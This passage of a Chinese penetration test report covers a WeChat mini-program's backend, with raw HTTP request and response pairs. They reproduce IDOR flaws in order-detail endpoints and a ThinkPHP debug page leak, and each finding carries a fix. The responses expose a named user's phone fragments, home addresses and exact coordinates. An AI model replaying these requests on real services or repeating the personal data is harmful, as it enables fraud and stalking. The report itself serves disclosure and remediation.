User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/8/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 12:23:09 GMT
content-type: application/json; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
strict-transport-security: max-age=31536000

{"errcode": 99, "msg": "没有订单", "data": null}
```

_请求包_

```http
GET /api/order/detail?id=1&access_token=（已脱敏） HTTP/1.1
Host: target3.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/8/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 12:23:15 GMT
content-type: application/json; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
strict-transport-security: max-age=31536000

{"errcode": 0, "data": {"id": 1, "order_sn": "G20201011182219268857", "daycode": 0, "user_id": 2, "goods_amount": "13.00", "member_discount": "0.00", "coupon_discount": "0.00", "other_discount": "0.00", "all_discount": "0.00", "points_deduction": "0.00", "balance_pay": "0.00", "express_price": "3.00", "payable": "16.00", "delivery_time": "2020-10-12 10:00", "user_coupon_id": 0, "pay_type": 0, "pay_model": "", "pay_status": 0, "pay_time": 0, "shop_id": 0, "station_id": 6, "status": 0, "create_time": "2020-10-11 18:22:19", "update_time": "1970-01-01 08:00:00", "remark": "", "group_buy": 0, "username": "陈良聪", "phone": "139****8806", "is_send": 0, "send_time": "2020-10-12 10:00", "is_confirm": 0, "confirm_time": 0, "is_cancel": 0, "cancel_time": 0, "is_recycle": 0, "is_comment": 0, "is_offline": 0, "is_sale": 0, "sale_time": 0, "apply_delete": 0, "is_delete": 0, "words": "", "store_id": 0, "express_lat": "21.641090", "express_lng": "110.918790", "buyer_lat": "21.641090", "buyer_lng": "110.918790", "address_id": 19, "address": "某市市茂南区人民政府 广东省某市市茂南区城南路某市市茂南区人民政府122", "person": null, "limit_time": 1602412639, "express_user_id": 0, "online": 1, "delivery_profit": "0.00", "store_profit": "0.00", "station_reward": "0.00", "distance": 644, "station": {"id": 6, "name": "开发区服务站(立升净水)", "shortname": "开发区站", "store_id": 0, "address": "茂南开发区永福南四街78号", "phone": "181****3951", "lat": "21.637556", "lng": "110.918319", "status": 1, "is_delete": 0, "create_time": "2020-10-08 13:43:16", "update_time": "2020-12-31 15:55:53", "user_id": 0, "logo": "https://img3.example.com/uploads/station/20201008/s_（已脱敏）.png", "logo_id": 346, "point": "5.00", "sort": 0, "deadline": "10", "unit_price": "0.00", "send_type": 0, "service_area": "[[110.918947,21.644537],[110.910328,21.64852],[110.90469,21.651477],[110.901026,21.652838],[110.900908,21.647423],[110.902786,21.642407],[110.908097,21.640822],[110.915178,21.641021],[110.915414,21.639665],[110.916294,21.635576],[110.916408,21.632136],[110.934518,21.632097],[110.935118,21.640913],[110.935118,21.640913]]", "take_time": "10:00", "urgent_price": "0.00", "merchant_id": "562935", "merchant_name": "壹配壹送", "merchant_tel": "189****8889", "balance": "0.00"}, "status_desc": "待付款", "num": 1, "detail": [{"title": "a5笔记本子精致", "cover": "https://img3.example.com/uploads/productCover/20201010/s_（已脱敏）.jpg", "id": 1, "order_id": 1, "product_id": 1, "number": 1, "price": "13.00", "amount": "13.00", "create_time": "2020-10-11 18:22:19", "points": 0, "attr": "", "attr_title": "", "is_delete": 0, "is_cancel": 0, "cancel_time": 0, "station_reward": "0.000000", "station_profit": "0.00"}], "payment": {"rest_time": -192851156}}}
```

**漏洞危害:**

遍历订单 id 可批量窃取用户姓名、手机号、收货地址与精确经纬度，可用于精准诈骗与跟踪。

**修复建议:**

order/detail 增加 order.user_id 归属校验；经纬度等高敏字段默认不下发。

### 5. [高危] 跑腿订单详情接口水平越权（IDOR）泄露收件地址与取件信息

**漏洞描述:**

跑腿订单详情接口 express/order_detail 未校验订单归属：id=1 返回 user_id=22 陈良聪订单，泄露姓名、手机号 139****8889、收货地址「下竹营 羊角镇下竹营201号」、经纬度、取件人信息全量字段。写操作对照：express/order_revoke?id=1 返回 errcode:404——写接口有归属校验。

**漏洞复现:**

1) 基线：express/order_list 返回 errcode:1「没有相关订单」（本人范围正常）；
2) 用 test 账号 token 调 GET /api/express/order_detail?id=1&access_token=（已脱敏） 200 errcode:0 他人订单（user_id=22 陈良聪 139****8889，address「下竹营 羊角镇下竹营201号」/经纬度/取件人信息全量）——IDOR 确认；
3) 写操作对照：express/order_revoke?id=1 返回 errcode:404（写接口有归属校验）。

_请求包_

```http
GET /api/express/order_detail?id=1&access_token=（已脱敏） HTTP/1.1
Host: target3.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/8/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 12:27:11 GMT
content-type: text/html; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
strict-transport-security: max-age=31536000
content-encoding: gzip

{"errcode": 0, "data": {"id": 1, "order_no": "E20200819131943622411", "daycode": 0, "before_station_id": 0, "station_id": 3, "user_id": 22, "order_type": 1, "goods_amount": "2.00", "member_discount": "0.00", "coupon_discount": "0.00", "other_discount": "0.00", "all_discount": "0.00", "points_deduction": "0.00", "balance_pay": "0.00", "express_price": "0.00", "urgent_price": "0.00", "payable": "2.00", "delivery_time": "2020-08-19 18:00", "before_delivery_time": 0, "pick_time": 0, "user_coupon_id": 0, "pay_type": 0, "pay_model": "", "pay_status": 0, "pay_time": 0, "status": 0, "username": "陈良聪", "phone": "139****8889", "is_send": 0, "send_time": "2020-08-19 18:00", "is_confirm": 0, "confirm_time": "1970-01-01 08:00", "is_cancel": 0, "cancel_time": 0, "is_recycle": 0, "is_comment": 0, "is_offline": 0, "is_sale": 0, "sale_time": 0, "apply_delete": 0, "is_delete": 0, "remark": "", "words": "", "store_id": 1, "express_lat": "21.695673", "express_lng": "111.003250", "buyer_lat": "21.675676", "buyer_lng": "110.915865", "address_id": 27, "address": "下竹营 羊角镇下竹营201号", "to_address": "", "express_user_id": 0, "create_time": "2020-08-19 13:19:43", "update_time": "1970-01-01 08:00:00", "limit_time": 1597815283, "receiving": "陈良聪 139****8889", "is_take": 0, "delivery_profit": "1.20", "delivery_profit_desc": "{\"base_profit\":{\"base_amount\":2,\"amount\":1.2,\"profit\":\"60\"},\"express_profit\":{\"base_amount\":\"0.00\",\"amount\":0,\"profit\":\"60\"},\"urgent_profit\":{\"base_amount\":0,\"amount\":0,\"profit\":\"60\"}}", "store_profit": "0.30", "distance": 0, "eprint_times": 0, "last_eprint_time": 0, "place_id": 0, "before_place_id": 0, "station": {"id": 3, "name": "迎宾服务站(酱影酒业)", "shortname": "迎宾站", "store_id": 0, "address": "茂南区河东街道华海雅居", "phone": "2984993", "lat": "21.658949", "lng": "110.935097", "status": 1, "is_delete": 0, "create_time": "2020-10-08 13:33:58", "update_time": "2020-11-22 10:35:34", "user_id": 0, "logo": "https://img3.example.com/uploads/station/20201008/s_（已脱敏）.png", "logo_id": 343, "point": "5.00", "sort": 0, "deadline": "10", "unit_price": "0.00", "send_type": 0, "service_area": "[[110.924484,21.65917],[110.943495,21.65901],[110.945684,21.659448],[110.948173,21.659269],[110.948473,21.65919],[110.948516,21.658681],[110.948629,21.658435],[110.948572,21.658244],[110.948576,21.658218],[110.948573,21.658325],[110.948559,21.658292],[110.948903,21.649417],[110.94856,21.640781],[110.940792,21.640981],[110.940964,21.644331],[110.924227,21.644491],[110.921866,21.644331],[110.924227,21.648799],[110.924441,21.657654],[110.924334,21.65899]]", "take_time": "10:00", "urgent_price": "0.00", "merchant_id": "562935", "merchant_name": "壹配壹送", "merchant_tel": "189****8889", "balance": "0.00"}, "place": "", "status_desc": "待付款", "type_desc": "代取快递", "num": 1, "detail": [{"id": 1, "order_id": 1, "title": "圆通速递", "cover": "https://target3.example.com//static/common/images/express/yuantong.jpg", "express_id": 4, "number": 1, "price": "2.00", "amount": "2.00", "create_time": "2020-08-19 13:19:43", "points": 0, "is_delete": 0, "is_cancel": 0, "cancel_time": 0, "redeem_code": "", "from_address_id": 0, "to_address_id": 0, "goods_type": "", "goods_type_id": 0, "weight": 0, "express_no": "", "send_imgs": null, "is_send": 0, "send_time": 0, "send_user_id": 0}], "payment": {"rest_time": -197448748}, "pay_type_list": [{"payment": 0, "name": "微信支付", "icon": "https://target3.example.com//static/common/images/wechatpay.png"}]}}
```

**漏洞危害:**

泄露家庭住址与取件相关信息，可导致包裹冒领与人身位置信息泄露。

**修复建议:**

express/order_detail 增加归属校验；redeem_code 类取件凭据仅对本人会话下发。

### 6. [中危] ThinkPHP app_debug 调试错误页信息泄露（内网 IP/物理路径/服务器变量）

**漏洞描述:**

后端 target3.example.com（ThinkPHP）app_debug 处于开启状态：访问不存在路径 actuator 返回 HTTP 404 + ThinkPHP「System Error」调试错误页，泄露 HttpException（App.php line 535）、错误信息「模块不存在:actuator」与框架调试源码片段。

**漏洞复现:**

GET /actuator（Host: target3.example.com，无需任何凭证）返回 HTTP 404 + ThinkPHP「System Error」调试模板，含 HttpException（App.php line 535）与错误信息「模块不存在:actuator」及框架调试源码片段——app_debug 开启确认。

_请求包_

```http
GET /actuator HTTP/1.1
Host: target3.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 NetType/WIFI MicroMessenger/7.0.20.1781(0x6700143B) WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977 Flue
Referer: https://servicewechat.com/
```

_响应包（漏洞证据）_

```http
HTTP/1.1 404
server: nginx
date: Sat, 21 Nov 2026 10:31:33 GMT
content-type: text/html; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
content-encoding: gzip

<!DOCTYPE html>

<html>

<head>

    <meta charset="UTF-8">

    <title>System Error</title>

    <meta name="robots" content="noindex,nofollow" />

    <meta name="viewport" content="width=device-width, initial-scale=1, user-scalable=no">

    <style>

        /* Base */

        body {

            color: #333;

            font: 14px Verdana, "Helvetica Neue", helvetica, Arial, 'Microsoft YaHei', sans-serif;

            margin: 0;

            padding: 0 20px 20px;

            word-break: break-word;

        }

        h1{

            margin: 10px 0 0;

            font-size: 28px;

            font-weight: 500;

            line-height: 32px;

        }

        h2{

            color: #4288ce;

            font-weight: 400;

            padding: 6px 0;

            margin: 6px 0 0;

            font-size: 18px;

            border-bottom: 1px solid #eee;

        }

        h3.subheading {

            color: #4288ce;

            margin: 6px 0 0;

            font-weight: 400;

        }

        h3{

            margin: 12px;

            font-size: 16px;

            font-weight: bold;

        }

        abbr{

            cursor: help;

            text-decoration: underline;

            text-decoration-style: dotted;

        }

        a{

            color: #868686;

            cursor: pointer;

        }

        a:hover{

            text-decoration: underline;

        }

        .line-error{

            background: #f8cbcb;

        }



        .echo table {

            width: 100%;

        }



        .echo pre {

            padding: 16px;

            overflow: auto;

            font-size: 85%;

            line-height: 1.45;

            background-color: #f7f7f7;

            border: 0;

            border-radius: 3px;

            font-family: Consolas, "Liberation Mono", Menlo, Courier, monospace;

        }



        .echo pre > pre {

            padding: 0;

            margin: 0;

        }

        /* Layout */

        .col-md-3 {

            width: 25%;

        }

        .col-md-9 {

            width: 75%;

        }

        [class^="col-md-"] {

            float: left;

        }

        .clearfix {

            clear:both;

        }

        @media only screen 

        and (min-device-width : 375px) 

        and (max-device-width : 667px) { 

            .col-md-3,

            .col-md-9 {

                width: 100%;

            }

        }

        /* Exception Info */

        .exception {

            margin-top: 20px;

        }

        .exception .message{

            padding: 12px;

            border: 1px solid #ddd;

            border-bottom: 0 none;

            line-height: 18px;

            font-size:16px;

            border-top-left-radius: 4px;

            border-top-right-radius: 4px;

            font-family: Consolas,"Liberation Mono",Courier,Verdana,"微软雅黑";

        }



        .exception .code{

            float: left;

            text-align: center;

            color: #fff;

            margin-right: 12px;

            padding: 16px;

            border-radius: 4px;

            background: #999;

        }

        .exception .source-code{

            padding: 6px;

            border: 1px solid #ddd;



            background: #f9f9f9;

            overflow-x: auto;



        }

        .exception .source-code pre{

            margin: 0;

        }

        .exception .source-code pre ol{

            margin: 0;

            color: #4288ce;

            display: inline-block;

            min-width: 100%;

            box-sizing: border-box;

        font-size:14px;

            font-family: "Century Gothic",Consolas,"Liberation Mono",Courier,Verdana;

            padding-left: 56px;

        }

        .exception .source-code pre li{

            border-left: 1px solid #ddd;

            height: 18px;

            line-height: 18px;

        }

        .exception .source-code pre code{

            color: #333;

            height: 100%;

            display: inline-block;

            border-left: 1px solid #fff;

        font-size:14px;

            font-family: Consolas,"Liberation Mono",Courier,Verdana,"微软雅黑";

        }

        .exception .trace{

            padding: 6px;

            border: 1px solid #ddd;

            border-top: 0 none;

            line-height: 16px;

        font-size:14px;

            font-family: Consolas,"Liberation Mono",Courier,Verdana,"微软雅黑";

        }

        .exception .trace ol{

            margin: 12px;

        }

        .exception .trace ol li{

            padding: 2px 4px;

        }

        .exception div:last-child{

            border-bottom-left-radius: 4px;

            border-bottom-right-radius: 4px;

        }



        /* Exception Variables */

        .exception-var table{

            width: 100%;

            margin: 12px 0;

            box-sizing: border-box;

            table-layout:fixed;

            word-wrap:break-word;            

        }

        .exception-var table caption{

            text-align: left;

            font-size: 16px;

            font-weight: bold;

            padding: 6px 0;

        }

        .exception-var table caption small{

            font-weight: 300;

            display: inline-block;

            margin-left: 10px;

            color: #ccc;

        }

        .exception-var table tbody{

            font-size: 13px;

            font-family: Consolas,"Liberation Mono",Courier,"微软雅黑";

        }

        .exception-var table td{

            padding: 0 6px;

            vertical-align: top;

            word-break: break-all;

        }

        .exception-var table td:first-child{

            width: 28%;

            font-weight: bold;

            white-space: nowrap;

        }

        .
```

**漏洞危害:**

泄露服务器物理路径、内网 IP 与框架版本，为后续渗透提供精确靶标信息。

**修复建议:**

生产环境设置 app_debug=false；自定义 404/500 错误页，禁止输出 $_SERVER 变量。

### 7. [信息] 本地存储登录页路由残留信息（login_pre_page）

**漏洞描述:**

静态扫描发现本地存储 login_pre_page 键残留页面路由信息（pages/me/me 及页面栈元数据）。经核对该值仅含路由与展示标记，不含 access_token、手机号等有效敏感凭据，属低风险存储残留，登记为信息级项并说明排除理由：无可直接利用的凭据内容。

**漏洞复现:**

静态发现：get_storage 枚举本地存储命中 login_pre_page 键，值为页面路由元数据（pages/me/me），不含可利用凭据——按 static finding 登记并排除。

**敏感信息位置:**

| 所在文件 | 敏感内容 |
|---|---|
| storage/login_pre_page | key：login_pre_page 值：{"__route__":"pages/me/me","route":"pages/me/me","__displayReporter":{},"options":{},"__hasReportHide__":false,"__hasReportExit__":false} —— 仅路由元数据，无凭据，排除 |

**漏洞危害:**

无直接危害；建议小程序在退出登录时清理存储残留以减少信息面。

**修复建议:**

logout 流程 clearStorage 清理 login_pre_page 等残留键。

## 测试覆盖度

- 功能点总数: 60
- 测试闭环: 13/60
- **未闭环: 47 个**

| 功能点 | 关联接口 | 状态 | 测试动作数 |
|---|---|---|---|
| ThinkPHP 调试错误页信息泄露 | https://target3.example.com/actuator | 已确认漏洞 | 2 |
| 公开数据查询（首页/场馆/课程/文章） | index/index, index/navbar, index/store, stadium/index, stadium/stadiums, stadium/stadiums_fields, curriculum/curriculum_list, activity/activity_list | 已测试无漏洞 | 2 |
| 场馆预订提交与支付 | stadium/submit_preview, stadium/submit, stadium/pay_data | 跳过(附原因) | 8 |
| 场馆订单查询与取消 | stadium/order_list, stadium/order_detail, stadium/order_detail_fields, stadium/revoke, stadium/revoke_detail, stadium/cancel_revoke_detail | 已确认漏洞 | 4 |
| 课程报名与学生信息管理 | curriculum/submit, curriculum/submit_preview, curriculum/pay_data, curriculum/student_save, curriculum/student_list, curriculum/student_detail, curriculum/order_list, curriculum/revoke | 已确认漏洞 | 3 |
| 活动报名与订单 | activity/submit, activity/submit_preview, activity/pay_data, activity/order_list, activity/order_detail, activity/revoke, activity/useing | 已确认漏洞 | 6 |
| 优惠券领取与核销 | coupon/receive, coupon/coupon_list, coupon/user_coupon, coupon/share-send, coupon/coupon_sell, coupon/sell_coupon_info, coupon/submit, coupon/pay_data | 跳过(附原因) | 2 |
| 店员助手核销（普通用户越权进入） | assistant/index, assistant/stadiums_send, assistant/stadiums_confirm, assistant/stadiums_revoke, assistant/stadiums_order_list, assistant/activity_send, assistant/activity_confirm, assistant/curriculum_order_status, assistant/curriculums | 已测试无漏洞 | 6 |
| 用户中心与登录 | user/index, user/address_list, user/address_detail, user/address_save, user/address_delete, user/band_phone, user/favorite, user/myfavorite, user/check_bind, passport/check_token, passport/register, passport/login, passport/signup, passport/unband, passport/login2 | 已测试无漏洞 | 7 |
| 商城订单与购物车 | order/order_list, order/detail, order/submit, order/pay_data, order/refund, order/refund_detail, order/revoke, order/confirm, order/comment, order/get_qrcode, order/again_order, order/meal_list, order/meal_detail | 已确认漏洞 | 5 |
| 跑腿快递下单与查询 | express/submit, express/take_submit, express/pay_data, express/order_list, express/order_detail, express/order_revoke, express/set_redeem_code, express/get_scan_preview, express/get_express_route, express/send_info, express/send_list | 已确认漏洞 | 4 |
| 服务站信息与绑定 | station 相关（station-picker/station-picker 页、user/set_station、user/station_log、index/get_station） | 跳过(附原因) | 3 |
| 活动动作与订单 | - | 跳过(附原因) | 2 |
